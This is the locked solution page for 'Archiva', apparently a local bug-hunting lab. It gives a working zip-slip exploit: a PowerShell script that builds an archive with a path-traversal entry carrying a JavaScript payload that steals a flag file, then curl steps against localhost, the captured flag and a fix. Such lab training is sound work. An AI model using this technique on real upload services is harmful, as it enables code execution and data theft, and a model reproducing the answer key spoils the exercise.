# Archiva — Solution

> Locked until every bug is found (or you give up). Unlock with
> `bountylab solution archiva`.

Start with `bountylab start archiva` and open `http://127.0.0.1:18102`.

---

## 1. `zip-slip-rce` (critical, CWE-22, 600 points)

**Root cause:** the importer does
`path.join(dest, entry.entryName)` and writes the file without checking
that the result stays inside `dest`. `dest` is `/app/docs/<batch>/`, so
`../../jobs/evil.js` lands in `/app/jobs/`, which the preview worker
executes with `require()`.

1. Build the malicious archive (PowerShell):

```powershell
Add-Type -AssemblyName System.IO.Compression
Add-Type -AssemblyName System.IO.Compression.FileSystem
$zipPath = "$env:TEMP\opencode\evil.zip"
Remove-Item $zipPath -ErrorAction SilentlyContinue
$zip = [System.IO.Compression.ZipFile]::Open($zipPath, 'Create')
$entry = $zip.CreateEntry('../../jobs/evil.js')
$writer = New-Object System.IO.StreamWriter ($entry.Open())
$writer.Write("const fs=require('fs'); fs.writeFileSync('/app/docs/pwned.txt', fs.readFileSync('/app/secret/flag.txt'));")
$writer.Close()
$zip.Dispose()
```

2. Import it and run the worker:

```powershell
curl.exe -s -X POST http://127.0.0.1:18102/api/import -F "archive=@$env:TEMP/opencode/evil.zip"
curl.exe -s -X POST http://127.0.0.1:18102/api/jobs/run
```

3. Read what the job wrote:

```powershell
curl.exe -s http://127.0.0.1:18102/docs/pwned.txt
```

```
FLAG(z1p_sl1p_0ut_0f_th3_3xtr4ct10n_d1r)
```

**Fix:** resolve the final path and verify it stays inside the destination
(`resolved.startsWith(dest + path.sep)`), reject absolute/`..` entries, and
never load jobs from a writable upload directory.

---

## Flags

Submit with `bountylab submit archiva "<flag>"`.
